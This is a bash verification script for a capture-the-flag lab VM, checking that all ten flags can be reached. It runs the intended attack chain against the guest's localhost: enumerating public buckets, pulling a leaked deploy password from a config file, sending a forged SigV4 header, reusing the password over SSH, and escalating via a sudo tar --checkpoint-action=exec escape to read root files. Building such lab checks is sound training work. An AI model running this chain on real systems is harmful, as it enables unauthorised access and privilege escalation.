#!/usr/bin/env bash
# verify.sh — proves all 10 flags are reachable, run from the host but
# exercising the guest's own loopback (via SSH) for every step, same
# as every other box in this series. The S3-compatible server only has
# its SSH port forwarded to the host (see boot-vm.sh), so every HTTP
# check below runs as a curl command executed over SSH against the
# guest's own localhost:9000, not directly from the build host.
set -euo pipefail
cd "$(dirname "$0")/.."

KEY="keys/ctfbuilder_ed25519"
PORT=2215
HOST="ctfbuilder@127.0.0.1"
SSH_OPTS=(-i "$KEY" -p "$PORT" -o StrictHostKeyChecking=accept-new -o UserKnownHostsFile=/dev/null -o ConnectTimeout=10)
RELEASE_SECRET=$(cat ../organizer/release-secret.txt)
DEPLOY_USER="nimbus-deploy"
DEPLOY_PASSWORD="Fr3ight-Deploy-2024!"
# Not a real signature -- s3server.py only checks the Credential=<key>/...
# component, matching exactly what aws/mc always send regardless of
# whether the server verifies the HMAC (see s3server.py's own docstring).
FAKE_SIGV4_AUTH="AWS4-HMAC-SHA256 Credential=nimbus-deploy-svc/20261125/us-east-1/s3/aws4_request, SignedHeaders=host, Signature=deadbeef"

SSH() { ssh "${SSH_OPTS[@]}" "$HOST" "$@"; }

check() {
    local n="$1" got="$2"
    local want
    want=$(python3 -c "
import hmac, hashlib
d = hmac.new('$RELEASE_SECRET'.encode(), f'cloudbreak-noob-bucket:$n'.encode(), hashlib.sha256).hexdigest()
print(f'HLC{{{d[:10]}}}')")
    if [ "$got" = "$want" ]; then
        echo "flag $n: OK ($got)"
    else
        echo "flag $n: MISMATCH got='$got' want='$want'" >&2
        exit 1
    fi
}

SSH "command -v curl >/dev/null 2>&1 || sudo apt-get install -y -qq curl >/dev/null 2>&1"

echo "== Flag 1-3: anonymous enumeration of the public 'public-assets' bucket =="
F1=$(SSH "curl -s http://localhost:9000/public-assets/welcome.txt" | grep -oE 'HLC\{[a-f0-9]{10}\}')
check 1 "$F1"
F2=$(SSH "curl -s http://localhost:9000/public-assets/README.md" | grep -oE 'HLC\{[a-f0-9]{10}\}')
check 2 "$F2"
DEPLOY_LOG=$(SSH "curl -s http://localhost:9000/public-assets/logs/deploy.log")
F3=$(echo "$DEPLOY_LOG" | grep -oE 'HLC\{[a-f0-9]{10}\}')
check 3 "$F3"
echo "$DEPLOY_LOG" | grep -q "nimbus-freight-backups" || { echo "deploy.log doesn't hint at the second bucket" >&2; exit 1; }

echo "== Flag 4-5: the second, unlisted-but-public 'backups' bucket =="
F4=$(SSH "curl -s http://localhost:9000/nimbus-freight-backups/README.txt" | grep -oE 'HLC\{[a-f0-9]{10}\}')
check 4 "$F4"
CONFIG=$(SSH "curl -s http://localhost:9000/nimbus-freight-backups/app-config.json")
F5=$(echo "$CONFIG" | grep -oE 'HLC\{[a-f0-9]{10}\}')
check 5 "$F5"
echo "$CONFIG" | grep -q "$DEPLOY_PASSWORD" || { echo "leaked storage credential not found in app-config.json" >&2; exit 1; }

echo "== Confirming the private bucket genuinely denies anonymous access =="
DENIED_CODE=$(SSH "curl -s -o /dev/null -w '%{http_code}' http://localhost:9000/nimbus-freight-private/memo.txt")
[ "$DENIED_CODE" = "403" ] || { echo "private bucket did not 403 an anonymous request (got $DENIED_CODE)" >&2; exit 1; }

echo "== Flag 6-7: the private bucket, using the leaked credential =="
F6=$(SSH "curl -s -H 'Authorization: $FAKE_SIGV4_AUTH' http://localhost:9000/nimbus-freight-private/memo.txt" | grep -oE 'HLC\{[a-f0-9]{10}\}')
check 6 "$F6"
F7=$(SSH "curl -s -H 'Authorization: $FAKE_SIGV4_AUTH' http://localhost:9000/nimbus-freight-private/employee_portal_creds.txt" | grep -oE 'HLC\{[a-f0-9]{10}\}')
check 7 "$F7"

echo "== Flag 8: SSH foothold via the reused credential =="
F8=$(SSH "sshpass -p '$DEPLOY_PASSWORD' ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null ${DEPLOY_USER}@localhost 'cat user.txt'" 2>/dev/null | grep -oE 'HLC\{[a-f0-9]{10}\}' || true)
if [ -z "$F8" ]; then
    SSH "command -v sshpass >/dev/null 2>&1 || sudo apt-get install -y -qq sshpass >/dev/null 2>&1"
    F8=$(SSH "sshpass -p '$DEPLOY_PASSWORD' ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null ${DEPLOY_USER}@localhost 'cat user.txt'" | grep -oE 'HLC\{[a-f0-9]{10}\}')
fi
check 8 "$F8"

echo "== Flag 9-10: the 'tar' GTFOBins escape (--checkpoint-action=exec), as nimbus-deploy =="
F9=$(SSH "sshpass -p '$DEPLOY_PASSWORD' ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null ${DEPLOY_USER}@localhost \"sudo tar cf /dev/null /dev/null --checkpoint=1 --checkpoint-action=exec='cat /var/backups/storage_audit.log'\"" | grep -oE 'HLC\{[a-f0-9]{10}\}')
check 9 "$F9"
F10=$(SSH "sshpass -p '$DEPLOY_PASSWORD' ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null ${DEPLOY_USER}@localhost \"sudo tar cf /dev/null /dev/null --checkpoint=1 --checkpoint-action=exec='cat /root/root.txt'\"" | grep -oE 'HLC\{[a-f0-9]{10}\}')
check 10 "$F10"

echo
echo "All 10 flags verified end-to-end."
